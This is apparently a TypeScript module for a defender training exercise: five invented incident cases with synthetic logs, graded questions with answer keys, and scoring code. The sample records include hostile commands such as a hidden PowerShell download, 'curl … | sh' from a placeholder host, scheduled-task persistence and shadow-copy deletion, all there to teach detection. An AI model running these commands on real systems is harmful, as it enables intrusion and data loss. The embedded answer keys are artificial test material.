import { analyze, normalize, type Context } from './engine';
import { remember } from './history';
import type { SavedRule } from './custom-rules';
import { ancestors, programName, type ProcessStart } from './process-tree';
import type { PriorAlert } from './chains';
import type { Evidence, SecurityEvent } from './types';

// Guided practice. Every person, computer, address and file here is made up. A case never touches stored events:
// its records run through the same engine as real ones, but nothing is saved.
type Step = { key: string; at: number; note?: string; event: Record<string, unknown> };
type Option = { id: string; text: string };
type Question = { id: string; text: string; points: number; why: string; answer: string[];
  /** "records" asks for every matching record. Optional records count neither way. */
  kind: 'one' | 'records'; options?: Option[]; optional?: string[] };
type PracticeCase = { id: string; title: string; level: 'Starter' | 'Intermediate' | 'Advanced'; minutes: number;
  brief: string; lesson: string; steps: Step[]; questions: Question[] };

const DAY = Date.UTC(2026, 4, 13, 9);
export const started = (host: string, user: string, id: string, by: [string, string], process: string, command: string, source = 'windows') =>
  ({ host, user, source, action: 'process', process, command, message: `${process} started`, parent_process: by[1],
    process_guid: 'practice-process-' + id, parent_process_guid: 'practice-process-' + by[0] });
export const signIn = (host: string, user: string, src_ip: string, outcome: 'success' | 'failure', source = 'windows') =>
  ({ host, user, src_ip, outcome, source, action: 'authentication', message: outcome === 'success' ? 'Sign-in accepted' : 'Sign-in rejected' });
export const note = (host: string, message: string, extra: Record<string, unknown> = {}) => ({ host, source: 'windows', action: 'log', message, ...extra });

const verdict = (answer: string, why: string): Question => ({ id: 'verdict', kind: 'one', points: 30, text: 'What is your verdict?', answer: [answer], why,
  options: [{ id: 'attack', text: 'Real attack' }, { id: 'benign', text: 'False alarm' }, { id: 'unsure', text: 'The records cannot settle it' }] });

export const practiceCases: PracticeCase[] = [
  {
    id: 'invoice', title: 'The invoice', level: 'Starter', minutes: 5,
    brief: 'Someone in HR opened an email attachment this morning. A few minutes later an alert arrived. Decide what happened on the laptop and what to do first.',
    lesson: 'Look at which program started the command. The same whoami is routine for an administrator and a warning when a document started the chain.',
    steps: [
      { key: 'a', at: 0, event: signIn('LAPTOP-HR-2', 'maya.hr', '198.51.100.21', 'success') },
      { key: 'b', at: 2, note: 'The attachment was opened. Opening a document is not an attack by itself.',
        event: started('LAPTOP-HR-2', 'maya.hr', 'word', ['mail', 'outlook.exe'], 'winword.exe', 'winword.exe invoice-4471.docm') },
      { key: 'c', at: 3, note: 'Word started a command window. This is the first record that makes no sense for reading an invoice.',
        event: started('LAPTOP-HR-2', 'maya.hr', 'shell', ['word', 'winword.exe'], 'cmd.exe', 'cmd.exe /c step.cmd') },
      { key: 'd', at: 3.5, note: 'The script asked which account it was running as. Attackers check this first.',
        event: started('LAPTOP-HR-2', 'maya.hr', 'who', ['shell', 'cmd.exe'], 'whoami.exe', 'whoami /all') },
      { key: 'e', at: 4, note: 'A hidden window downloaded another file.',
        event: started('LAPTOP-HR-2', 'maya.hr', 'fetch', ['shell', 'cmd.exe'], 'powershell.exe', 'powershell.exe -WindowStyle Hidden Invoke-WebRequest https://files.example.invalid/update.bin -OutFile update.bin') },
      { key: 'f', at: 5, note: 'A scheduled task makes the file run again after a restart.',
        event: started('LAPTOP-HR-2', 'maya.hr', 'task', ['fetch', 'powershell.exe'], 'schtasks.exe', 'schtasks /create /tn Updater /tr update.bin /sc onlogon') },
      { key: 'g', at: 6, note: 'The same command on another computer, typed by an administrator. It is unrelated.',
        event: started('PC-IT-1', 'omar.it', 'itwho', ['itshell', 'cmd.exe'], 'whoami.exe', 'whoami /all') },
      { key: 'h', at: 8, event: note('BACKUP-1', 'Scheduled backup completed successfully', { user: 'svc-backup' }) },
    ],
    questions: [
      verdict('attack', 'A document started a command window, which downloaded a hidden file and set it to run again. No normal invoice does this.'),
      { id: 'first', kind: 'one', points: 20, text: 'Which is the first record that shows something is wrong?', answer: ['c'],
        options: [{ id: 'b', text: 'Outlook started Word' }, { id: 'c', text: 'Word started a command window' }, { id: 'd', text: 'whoami ran on the HR laptop' }, { id: 'g', text: 'whoami ran on the IT computer' }],
        why: 'People open documents from email all day. Word starting a command window is the first step that a document should never need.' },
      { id: 'records', kind: 'records', points: 30, text: 'Select every record that belongs to the attack.', answer: ['c', 'd', 'e', 'f'], optional: ['b'],
        why: 'The process tree connects these four: Word, the command window, then whoami, the download and the scheduled task. The IT administrator ran the same whoami, but nothing links that computer to the laptop.' },
      { id: 'action', kind: 'one', points: 20, text: 'What do you do first?', answer: ['isolate'],
        options: [{ id: 'delete', text: 'Delete the document and close the alert' }, { id: 'isolate', text: 'Take the laptop off the network and keep it switched on' }, { id: 'restart', text: 'Restart the laptop to stop the program' }, { id: 'wait', text: 'Wait for a second alert' }],
        why: 'Cutting the network stops the attacker while the evidence stays in memory. A restart would lose that evidence, and here it would also run the scheduled task.' },
    ],
  },
  {
    id: 'monday', title: 'Monday morning failures', level: 'Starter', minutes: 5,
    brief: 'A high alert says an account signed in after many failures. It looks like someone guessed a password. Check whether the records support that.',
    lesson: 'A correct detection can still be a false alarm. Look for a known address, a machine-like rhythm and a recorded change before calling it an attack.',
    steps: [
      { key: 'a', at: -1440, note: 'Yesterday the same account signed in from the same address. This is its normal pattern.',
        event: signIn('FILES-1', 'svc-backup', '198.51.100.40', 'success') },
      { key: 'b', at: -30, note: 'The password was changed under an approved ticket, half an hour before the failures.',
        event: note('DC-1', 'Password changed for svc-backup. Approved change CHG-1042', { user: 'dana.admin' }) },
      ...[0, 1, 2, 3, 4, 5].map((n): Step => ({ key: 'f' + n, at: n, event: signIn('FILES-1', 'svc-backup', '198.51.100.40', 'failure'),
        note: n ? undefined : 'Six failures exactly one minute apart from the backup server: a program retrying the old password.' })),
      { key: 'c', at: 5.5, note: 'The change record says the backup job now has the new password.',
        event: note('BACKUP-1', 'Stored credential updated for the nightly job. Approved change CHG-1042', { user: 'dana.admin' }) },
      { key: 'g', at: 6, note: 'The job got in once the new password was stored. This sign-in raised the alert.', event: signIn('FILES-1', 'svc-backup', '198.51.100.40', 'success') },
      { key: 'd', at: 8, note: 'Someone else mistyped a password once. Unrelated.', event: signIn('FILES-1', 'leo.sales', '198.51.100.77', 'failure') },
    ],
    questions: [
      verdict('benign', 'The backup server kept trying an old password after an approved change. The address, the account and the timing all match its normal job.'),
      { id: 'reason', kind: 'one', points: 20, text: 'What is the strongest sign that a person was not guessing?', answer: ['rhythm'],
        options: [{ id: 'few', text: 'There were only six failures' }, { id: 'rhythm', text: 'The usual address retried exactly once a minute after a password change' }, { id: 'name', text: 'The account name starts with svc' }, { id: 'day', text: 'It happened on a Monday' }],
        why: 'A known address, a fixed rhythm and an approved change explain every failure. The other facts would be equally true during an attack.' },
      { id: 'records', kind: 'records', points: 30, text: 'Select the records that support the harmless explanation, apart from the failures.', answer: ['a', 'b', 'c'],
        optional: ['f0', 'f1', 'f2', 'f3', 'f4', 'f5', 'g'], why: 'Yesterday’s normal sign-in shows the address belongs there. The two change records show why it failed and why it works again.' },
      { id: 'action', kind: 'one', points: 20, text: 'How do you finish?', answer: ['close'],
        options: [{ id: 'block', text: 'Block the address' }, { id: 'close', text: 'Mark it as a false positive and write down why' }, { id: 'ignore', text: 'Leave the alert open and move on' }, { id: 'rule', text: 'Switch the detection off' }],
        why: 'Blocking the address would stop the backups. A written reason helps the next analyst, and the detection is still needed for real guessing.' },
    ],
  },
  {
    id: 'spray', title: 'One address, many names', level: 'Intermediate', minutes: 7,
    brief: 'Several people failed to sign in to the remote access gateway within a few minutes. Nobody has called the help desk. Find out whether anyone got in.',
    lesson: 'Count failures by address as well as by account. One failure per person looks harmless until the same address is behind all of them.',
    steps: [
      ...['ana', 'ben', 'chloe', 'dev', 'elif', 'finn'].map((name, i): Step => ({ key: 's' + i, at: i * 0.5, event: signIn('VPN-1', name + '.staff', '203.0.113.90', 'failure'),
        note: i ? undefined : 'Six different accounts, one failure each, all from 203.0.113.90. A lockout rule per account would see nothing.' })),
      { key: 'x', at: 1, note: 'Grace mistyped a password at her usual address and then got in. Unrelated.', event: signIn('VPN-1', 'grace.staff', '198.51.100.14', 'failure') },
      { key: 'y', at: 2, event: signIn('VPN-1', 'grace.staff', '198.51.100.14', 'success') },
      { key: 'p', at: 4, note: 'The same address signed in as Hana. One password worked.', event: signIn('VPN-1', 'hana.finance', '203.0.113.90', 'success') },
      { key: 'q', at: 9, note: 'Hana’s account then opened the payroll share, still from the attacker’s address.',
        event: { host: 'FILES-1', user: 'hana.finance', src_ip: '203.0.113.90', source: 'windows', action: 'network', outcome: 'success', message: 'Connected to the payroll file share' } },
      { key: 'z', at: 12, event: note('VPN-1', 'Gateway health check successful', { user: 'system' }) },
    ],
    questions: [
      verdict('attack', 'One address tried one password on many accounts, one of them worked and the account then opened payroll files.'),
      { id: 'type', kind: 'one', points: 15, text: 'Which kind of attack is this?', answer: ['spray'],
        options: [{ id: 'brute', text: 'Brute force: many passwords on one account' }, { id: 'spray', text: 'Password spraying: a common password on many accounts' }, { id: 'phish', text: 'Phishing: someone typed a password into a fake page' }, { id: 'insider', text: 'An employee misusing their own access' }],
        why: 'Each account failed only once, and the address stayed the same. That is spraying, ATT&CK technique T1110.003.' },
      { id: 'account', kind: 'one', points: 20, text: 'Whose account needs action first?', answer: ['hana'],
        options: [{ id: 'ana', text: 'Ana, whose account failed first' }, { id: 'grace', text: 'Grace, who failed and then signed in' }, { id: 'hana', text: 'Hana, who never failed' }, { id: 'all', text: 'Nobody, because the failures stopped' }],
        why: 'Hana has no failure at all, so a search for failed sign-ins misses her. The attacking address signed in as her on the first try. Grace used her own address.' },
      { id: 'records', kind: 'records', points: 25, text: 'Select every record that belongs to the attack.', answer: ['s0', 's1', 's2', 's3', 's4', 's5', 'p', 'q'],
        why: 'All eight share the address 203.0.113.90. Searching for that address finds them in one step.' },
      { id: 'action', kind: 'one', points: 10, text: 'What do you do first?', answer: ['revoke'],
        options: [{ id: 'reset', text: 'Reset the passwords of the six accounts that failed' }, { id: 'revoke', text: 'End Hana’s sessions, lock the account and block the address' }, { id: 'mail', text: 'Email all staff about strong passwords' }, { id: 'close', text: 'Close it, because the gateway worked as designed' }],
        why: 'The attacker is inside with Hana’s account now. A new password alone may leave the open session working.' },
    ],
  },
  {
    id: 'upload', title: 'The photo upload', level: 'Intermediate', minutes: 7,
    brief: 'The public website lets customers upload photos. An alert says the web server started a command tool. Work out how the attacker got in and which records are normal.',
    lesson: 'A web server handles requests. When it starts a shell, look for the file that a visitor uploaded just before.',
    steps: [
      { key: 'a', at: 0, event: { host: 'WEB-1', source: 'linux', action: 'log', src_ip: '198.51.100.30', message: 'GET /gallery 200' } },
      { key: 'b', at: 4, note: 'The way in: a script was uploaded where a photo belongs.',
        event: { host: 'WEB-1', source: 'linux', action: 'log', src_ip: '203.0.113.17', message: 'POST /upload 200 stored as uploads/holiday.php' } },
      { key: 'c', at: 5, note: 'The visitor opened the uploaded script, which made the server run it.',
        event: { host: 'WEB-1', source: 'linux', action: 'log', src_ip: '203.0.113.17', message: 'GET /uploads/holiday.php 200' } },
      { key: 'd', at: 5.1, note: 'The web server started a shell at the same moment.',
        event: started('WEB-1', 'www-data', 'webshell', ['web', 'php-fpm'], 'sh', 'sh -c id', 'linux') },
      { key: 'e', at: 5.2, event: started('WEB-1', 'www-data', 'webid', ['webshell', 'sh'], 'id', 'id', 'linux') },
      { key: 'f', at: 6, note: 'A download was run directly without being saved or checked.',
        event: started('WEB-1', 'www-data', 'webget', ['web', 'php-fpm'], 'sh', 'sh -c "curl https://files.example.invalid/setup | sh"', 'linux') },
      { key: 'g', at: 7, note: 'An administrator signed in over SSH with a key and ran the same id command. Unrelated.',
        event: { host: 'WEB-1', source: 'linux', message: 'sshd[812]: Accepted publickey for omar from 198.51.100.8' } },
      { key: 'h', at: 7.5, event: started('WEB-1', 'omar', 'adminid', ['adminshell', 'bash'], 'id', 'id', 'linux') },
    ],
    questions: [
      verdict('attack', 'A visitor uploaded a script, opened it and used it to run commands on the server.'),
      { id: 'entry', kind: 'one', points: 25, text: 'How did the attacker get in?', answer: ['upload'],
        options: [{ id: 'ssh', text: 'They signed in over SSH' }, { id: 'upload', text: 'They uploaded a script through the photo form' }, { id: 'mail', text: 'Someone opened an email attachment' }, { id: 'unknown', text: 'The records do not show it' }],
        why: 'holiday.php was stored by the upload form and opened a minute later. The shell started within seconds. This is a web shell, ATT&CK technique T1505.003. The SSH sign-in came later and used a key.' },
      { id: 'records', kind: 'records', points: 30, text: 'Select every record that belongs to the attack.', answer: ['b', 'c', 'd', 'e', 'f'],
        why: 'Two web requests from 203.0.113.17 and three programs run as www-data. The id command by omar came from an ordinary shell after an SSH sign-in.' },
      { id: 'action', kind: 'one', points: 15, text: 'What do you do first?', answer: ['contain'],
        options: [{ id: 'delete', text: 'Delete holiday.php and carry on' }, { id: 'contain', text: 'Take the server off the internet and save a copy of the uploads and logs' }, { id: 'omar', text: 'Disable the administrator’s SSH key' }, { id: 'scan', text: 'Restart the web server' }],
        why: 'The downloaded program may still be running, so deleting one file is not enough. The saved copy shows what was uploaded and what else was touched.' },
    ],
  },
  {
    id: 'maintenance', title: 'The maintenance window', level: 'Advanced', minutes: 10,
    brief: 'Several serious alerts arrived during an approved maintenance window. A colleague says it is only maintenance. Check whether that explains what happened on the file server.',
    lesson: 'An approved change covers specific computers, people and actions. Compare each one before you accept it as an explanation.',
    steps: [
      { key: 'a', at: 0, note: 'The approval covers updates on APP-2 by Dana. It says nothing about FILES-1.',
        event: note('APP-2', 'Maintenance started. Approved change CHG-2077: install updates on APP-2', { user: 'dana.admin' }) },
      { key: 'b', at: 6, note: 'An unexpected account signed in to the file server.', event: signIn('FILES-1', 'svc-print', '198.51.100.63', 'success') },
      { key: 'c', at: 8, note: 'A remote tool opened a command window with full rights.',
        event: started('FILES-1', 'svc-print', 'remote', ['remotesvc', 'services.exe'], 'psexesvc.exe', 'psexec.exe -s cmd') },
      { key: 'd', at: 10, note: 'Virus protection was turned off.',
        event: { host: 'FILES-1', source: 'windows', event_id: 5001, provider: 'Microsoft-Windows-Windows Defender', user: 'svc-print', message: 'Real-time protection was disabled' } },
      { key: 'e', at: 12, note: 'The saved copies that could undo an encryption were deleted.',
        event: started('FILES-1', 'svc-print', 'copies', ['remoteshell', 'cmd.exe'], 'vssadmin.exe', 'vssadmin delete shadows /all /quiet') },
      { key: 'f', at: 14, note: 'The log that records these steps was cleared.', event: { host: 'FILES-1', source: 'windows', event_id: 1102, user: 'svc-print', message: 'The audit log was cleared' } },
      { key: 'g', at: 15, event: note('APP-2', 'Updates installed. Restart required', { user: 'dana.admin' }) },
      { key: 'h', at: 18, event: note('APP-2', 'Maintenance finished. Approved change CHG-2077 closed', { user: 'dana.admin' }) },
    ],
    questions: [
      verdict('attack', 'Remote access, protection off, saved copies deleted and the log cleared, all within eight minutes. This is what attackers do shortly before encrypting files.'),
      { id: 'ticket', kind: 'one', points: 25, text: 'Does the approved change explain the file server?', answer: ['no'],
        options: [{ id: 'yes', text: 'Yes, everything happened inside the window' }, { id: 'partly', text: 'Yes, because administrators clear logs during updates' }, { id: 'no', text: 'No, it covers another computer, another person and other work' }, { id: 'unknown', text: 'It cannot be checked' }],
        why: 'CHG-2077 lets Dana update APP-2. FILES-1 was changed by svc-print, a printing account. Matching times are the only thing in common.' },
      { id: 'records', kind: 'records', points: 25, text: 'Select every record that belongs to the attack.', answer: ['b', 'c', 'd', 'e', 'f'],
        why: 'All five are on FILES-1 with the same account. The three records on APP-2 match the approved change.' },
      { id: 'action', kind: 'one', points: 20, text: 'What is most urgent?', answer: ['cut'],
        options: [{ id: 'ask', text: 'Email Dana and wait for a reply' }, { id: 'cut', text: 'Take FILES-1 off the network, disable svc-print and check that offline backups are safe' }, { id: 'av', text: 'Turn virus protection back on and keep watching' }, { id: 'restore', text: 'Restore the deleted copies first' }],
        why: 'Encryption usually follows within minutes. Cutting the network and the account stops it from spreading, and the offline backups are now the only way back.' },
    ],
  },
];

export type PracticeRecord = { key: string; timestamp: string; host: string; user: string; action: string; outcome: string; src_ip: string;
  command: string; message: string; started_by: string; risk: number; severity: string; title: string; evidence: Evidence[] };

/** Runs made-up records through the real engine, in the given order. Nothing is stored. */
export function replay(records: { key: string; time: number; event: Record<string, unknown> }[], custom: SavedRule[] = []): PracticeRecord[] {
  const recent: SecurityEvent[] = [], starts: SecurityEvent[] = [], alerts: PriorAlert[] = [], context: Context = { custom };
  return records.map(({ key, time, event: raw }) => {
    const event = normalize({ ...raw, timestamp: new Date(time).toISOString() }, true);
    event.id = key;
    const above = event.parent_id ? ancestors(event as ProcessStart, starts.filter(s => s.host === event.host) as ProcessStart[]) : [];
    const finding = analyze(event, recent, [], [], alerts, undefined, undefined, above, context);
    recent.push(event);
    remember(context, event, finding);
    if (event.process_id) starts.push(event);
    if (finding.risk >= 55) alerts.push({ id: key, title: finding.title, timestamp: event.timestamp, host: event.host, user: event.user, techniques: finding.techniques, sample: true });
    return { key, timestamp: event.timestamp, host: event.host, user: event.user === 'unknown' ? '' : event.user, action: event.action, outcome: event.outcome === 'unknown' ? '' : event.outcome,
      src_ip: event.src_ip, command: event.command, message: event.message, started_by: programName(event.parent || ''),
      risk: finding.risk, severity: finding.severity, title: finding.risk >= 55 ? finding.title : '', evidence: finding.evidence };
  });
}

export const practiceRecords = (item: PracticeCase) => replay([...item.steps].sort((a, b) => a.at - b.at).map(s => ({ key: s.key, time: DAY + s.at * 60_000, event: s.event })));

export const practiceList = () => practiceCases.map(({ id, title, level, minutes, brief, steps }) => ({ id, title, level, minutes, brief, records: steps.length }));

/** One case for the screen, without its answers. */
export function practiceCase(id: string) {
  const item = practiceCases.find(c => c.id === id);
  if (!item) return null;
  return { id, title: item.title, level: item.level, minutes: item.minutes, brief: item.brief, records: practiceRecords(item),
    questions: item.questions.map(({ id, kind, text, options, points }) => ({ id, kind, text, points, options: options ?? null })) };
}

export type PracticeResult = NonNullable<ReturnType<typeof scorePractice>>;
/** Scores each answer. Picking everything does not pay: a wrong record cancels a right one. */
export function scorePractice(id: string, answers: Record<string, unknown>) {
  const item = practiceCases.find(c => c.id === id);
  if (!item) return null;
  const total = item.questions.reduce((sum, q) => sum + q.points, 0);
  let earned = 0;
  const questions = item.questions.map(q => {
    const allowed = new Set(q.kind === 'records' ? item.steps.map(s => s.key) : q.options!.map(o => o.id));
    const given = answers[q.id], picked = [...new Set(Array.isArray(given) ? given : [given])].filter((v): v is string => typeof v === 'string' && allowed.has(v)).slice(0, 50);
    const right = picked.filter(v => q.answer.includes(v)), wrong = picked.filter(v => !q.answer.includes(v) && !q.optional?.includes(v));
    const share = q.kind === 'one' ? Number(picked.length === 1 && right.length === 1) : Math.max(0, right.length - wrong.length) / q.answer.length;
    const points = Math.round(q.points * share);
    earned += points;
    return { id: q.id, picked, answer: q.answer, points, of: q.points, why: q.why,
      missed: q.kind === 'records' ? q.answer.filter(v => !picked.includes(v)) : [], extra: q.kind === 'records' ? wrong : [] };
  });
  return { id, score: Math.round(earned / total * 100), questions, lesson: item.lesson,
    notes: Object.fromEntries(item.steps.flatMap(s => s.note ? [[s.key, s.note]] : [])) as Record<string, string> };
}
